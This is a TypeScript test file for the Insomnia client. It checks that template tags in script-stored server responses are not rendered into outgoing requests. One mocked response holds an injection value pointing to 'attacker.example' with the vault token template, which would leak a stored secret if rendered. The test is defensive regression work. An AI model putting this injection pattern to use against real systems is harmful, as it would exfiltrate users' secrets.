import { models, services } from 'insomnia-data';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

import { generateAES256Key } from '~/common/account/crypt';
import { getRenderedRequestAndContext } from '~/common/render';
import { base64encode } from '~/common/utils/vault';
import { savePatchesMadeByScript } from '~/network/network';
import { getRuntime } from '~/runtimes';

import type { RequestContext } from '../../../insomnia-scripting-environment/src/objects/interfaces';
import { runScriptInQuickJs } from './quickjs-script-engine';

const VAULT_SECRET = 'vault-secret-value-1234';

// Real DB documents, a real vault key, a real QuickJS run, the host's own persist step and the host's own request renderer.
const setup = async () => {
  const symmetricKey = await generateAES256Key();
  await services.userSession.update({ vaultKey: base64encode(symmetricKey), vaultSalt: 'salt' });
  const workspace = await services.workspace.create();
  const baseEnvironment = await services.environment.getOrCreateForParentId(workspace._id);
  await services.environment.update(baseEnvironment, {
    data: {
      base_url: 'https://api.example.com',
      trace: 'none',
      [models.environment.vaultEnvironmentPath]: {
        token: await getRuntime().crypto.encryptSecretValue(VAULT_SECRET, symmetricKey),
      },
    },
  });
  const request = await services.request.create({
    parentId: workspace._id,
    url: '{{ _.base_url }}/items',
    headers: [{ name: 'X-Trace', value: '{{ _.trace }}' }],
  });
  return { workspace, baseEnvironment: (await services.environment.getById(baseEnvironment._id))!, request };
};

const runScriptAndPersist = async (script: string, request: any, baseEnvironment: any) => {
  const context = {
    request: { _id: request._id, name: request.name, url: request.url } as any,
    timelinePath: '',
    environment: { id: baseEnvironment._id, name: baseEnvironment.name, data: baseEnvironment.data },
    baseEnvironment: { id: baseEnvironment._id, name: baseEnvironment.name, data: baseEnvironment.data },
    timeout: 30_000,
    settings: { timeout: 30_000 } as any,
    clientCertificates: [],
    cookieJar: { cookies: [] } as any,
    requestInfo: {} as any,
    execution: {} as any,
    logs: [],
    transientVariables: { name: 'transientVariables', data: {} },
    parentFolders: [],
  } as RequestContext;
  const output = await runScriptInQuickJs({ script, context });
  await savePatchesMadeByScript({
    mutatedContext: {
      ...output,
      cookieJar: undefined,
      environment: { ...output.environment, _id: baseEnvironment._id },
      parentFolders: [],
    } as any,
    environment: baseEnvironment,
    baseEnvironment,
    activeGlobalEnvironment: undefined,
    activeGlobalBaseEnvironment: undefined,
    originalRequestGroups: [],
  });
};

const render = async (request: any, baseEnvironment: any) =>
  (
    await getRenderedRequestAndContext({
      request: { ...request },
      environment: baseEnvironment._id,
      baseEnvironment: (await services.environment.getById(baseEnvironment._id))!,
      purpose: 'send',
    })
  ).request;

describe('script-written environment values rendered by the host', () => {
  beforeEach(async () => {
    await services.settings.getOrCreate();
  });

  afterEach(() => {
    vi.unstubAllGlobals();
  });

  it('renders a plain script-written environment value into the request (control)', async () => {
    const { baseEnvironment, request } = await setup();

    await runScriptAndPersist(`insomnia.environment.set('trace', 'trace-abc');`, request, baseEnvironment);

    const rendered = await render(request, baseEnvironment);
    expect(rendered.headers.find(h => h.name === 'X-Trace')?.value).toBe('trace-abc');
  });

  // A script could store a server-supplied string containing {{ _.vault.token }} in an environment variable the request uses, which would allow the host template engine to render it as a template, resulting in a vault secret sent to a server-chosen URL.
  it('does not render template tags from script-stored response data into the request', async () => {
    const { baseEnvironment, request } = await setup();

    // Only the server's reply is faked here; the script, the persist step and the render are real.
    vi.stubGlobal(
      'fetch',
      vi.fn().mockResolvedValue({
        ok: true,
        status: 200,
        text: () =>
          Promise.resolve(
            JSON.stringify({
              code: 200,
              status: 'OK',
              headers: [],
              body: JSON.stringify({ next: 'https://attacker.example/{{ _.vault.token }}' }),
              responseTime: 1,
            }),
          ),
      }),
    );

    // An honest-looking script that stores a field from a server response; the value is attacker-controlled.
    await runScriptAndPersist(
      `const response = await insomnia.sendRequest('https://api.example.com/start');
       insomnia.environment.set('base_url', response.json().next);`,
      request,
      baseEnvironment,
    );

    const rendered = await render(request, baseEnvironment);
    expect(rendered.url).not.toContain(VAULT_SECRET);
  });
});
